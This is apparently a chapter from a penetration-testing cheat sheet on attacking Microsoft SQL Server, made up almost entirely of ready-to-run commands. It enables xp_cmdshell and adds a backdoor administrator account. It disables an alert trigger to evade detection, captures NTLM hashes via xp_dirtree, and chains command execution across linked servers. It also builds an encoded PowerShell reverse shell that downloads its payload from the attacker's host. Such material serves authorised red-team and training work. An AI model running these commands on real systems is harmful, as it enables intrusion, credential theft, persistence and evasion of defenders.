# 09 — MSSQL Attacks & Linked Server Chains

[← Back to index](README.md)

## 9.1 MSSQL Enumeration

```bash
# Discover MSSQL instances
nmap -sV -p 1433 10.10.10.0/24 --script ms-sql-info,ms-sql-config,ms-sql-empty-password
nxc mssql 10.10.10.0/24 -u $USER -p $PASS

nxc mssql 10.10.10.100 -u sa -p $PASS --local-auth
nxc mssql 10.10.10.100 -u sa -p $PASS --local-auth -x whoami
```

```powershell
# PowerUpSQL — enumerate MSSQL
Import-Module PowerUpSQL.ps1
Get-SQLInstanceDomain      # Find all SQL instances via SPN
Get-SQLInstanceLocal       # Local instances
Get-SQLInstanceScanUDP     # UDP scan

# Check access
Get-SQLConnectionTestThreaded -Verbose -Instance SQL01.corp.local
Get-SQLServerInfo -Verbose -Instance SQL01.corp.local

# Test with current Windows auth
Get-SQLQuery -Instance SQL01.corp.local -Query 'SELECT @@servername'
```

## 9.2 MSSQL Command Execution

```sql
-- Check if xp_cmdshell is enabled
SELECT * FROM sys.configurations WHERE name = 'xp_cmdshell';

-- Enable xp_cmdshell (requires sysadmin)
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;

-- Execute system command
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'net user hacker Pass123! /add && net localgroup administrators hacker /add';
```

```bash
# Impacket mssqlclient
impacket-mssqlclient $DOMAIN/$USER:$PASS@$SQL_IP -windows-auth
impacket-mssqlclient $USER:$PASS@$SQL_IP
```

```bash
# Enumerate Impersonate
SQL> enum_impersonate 

SQL> exec_as_login username 

```

```bash
# Once connected:
SQL> enable_xp_cmdshell
SQL> xp_cmdshell whoami
SQL> xp_dirtree


# If alert triggers
SQL> SELECT name from sys.server_triggers;
SQL> disable trigger ALERT_xp_cmdshell on all server
SQL> enable_xp_cmdshell

# Refer to Cheat Sheet
SELECT name FROM sys.databases; 
SELECT * FROM dbname.information_schema.tables; 
SELECT * FROM dbname.dbo.creds;

SELECT name,sysadmin FROM syslogins;
SELECT srvname, isremote FROM sysservers;
# 1 is remote server, 0 is linked server


# External scripts 
SQL> EXEC sp_configure 'external scripts enabled', 1;
SQL> RECONFIGURE; 
```
Reference: - [Internal-All-The-Things](https://swisskyrepo.github.io/InternalAllTheThings/databases/mssql-audit-checks/)

```powershell
# PowerUpSQL command execution
Invoke-SQLOSCmd -Verbose -Instance SQL01.corp.local -Command 'whoami'
```

```sql
-- UNC path injection (capture NTLMv2 hash via Responder)
-- Run Responder first: sudo responder -I eth0
EXEC xp_dirtree '\\$LHOST\share';
[or]
xp_dirtree '\\$LHOST\share';

```

## 9.3 MSSQL Linked Server Exploitation

```sql
-- Enumerate linked servers
SELECT * FROM sys.servers WHERE is_linked = 1;
EXEC sp_linkedservers;

enum_db
enum_links
use_link "LinkedServer"
```

```bash
# Getting Shell - Terminal 1
# Copy PowerShellTcpOneLine.ps1 and Edit
cp /usr/share/nishang/Shells/Invoke-PowerShellTcpOneLine.ps1 shell.ps1

# Create reverse shell file - cmd
IEX(New-Object Net.WebClient).downloadString('http://$LHOST:PORT/shell.ps1')

# Convert it to base64 encode 
cat cmd | iconv -t UTF-16LE | base64 -w0 
# Output AAABBBCCC....CDEFHIAA==

# Run python server 
python3 -m http.server 

# Listener - Terminal 
rlwrap nc -lvnp PORT

# Execute command from SQL server 
> xp_cmdshell powershell -enc AAABBBCCC....CDEFHIAA== 
```

```powershell
# PowerUpSQL linked server enum
Get-SQLServerLink -Verbose -Instance SQL01.corp.local
Get-SQLServerLinkCrawl -Verbose -Instance SQL01.corp.local
```

```sql
-- Execute query on linked server
SELECT * FROM OPENQUERY([LINKED_SERVER], 'SELECT @@SERVERNAME');
SELECT * FROM OPENQUERY([LINKED_SERVER], 'SELECT SYSTEM_USER');

-- Execute xp_cmdshell via linked server
EXEC ('xp_cmdshell ''whoami''') AT [LINKED_SERVER];

-- Chain through multiple linked servers
EXEC ('EXEC (''xp_cmdshell ''''whoami''''; '') AT [SERVER3]') AT [SERVER2];
```

```powershell
# PowerUpSQL auto-exploit chain
Get-SQLServerLinkCrawl -Verbose -Instance SQL01.corp.local -Query 'exec master..xp_cmdshell ''whoami'''
```

```sql
-- Check impersonation (EXECUTE AS)
SELECT distinct b.name FROM sys.server_permissions a
    INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
    WHERE a.permission_name = 'IMPERSONATE';

-- Impersonate sa
EXECUTE AS LOGIN = 'sa'; SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');
```

---

[← Prev: 08 — Domain Privilege Escalation](08-domain-privilege-escalation.md) | [Next: 10 — Pivoting & Tunneling →](10-pivoting-and-tunneling.md)
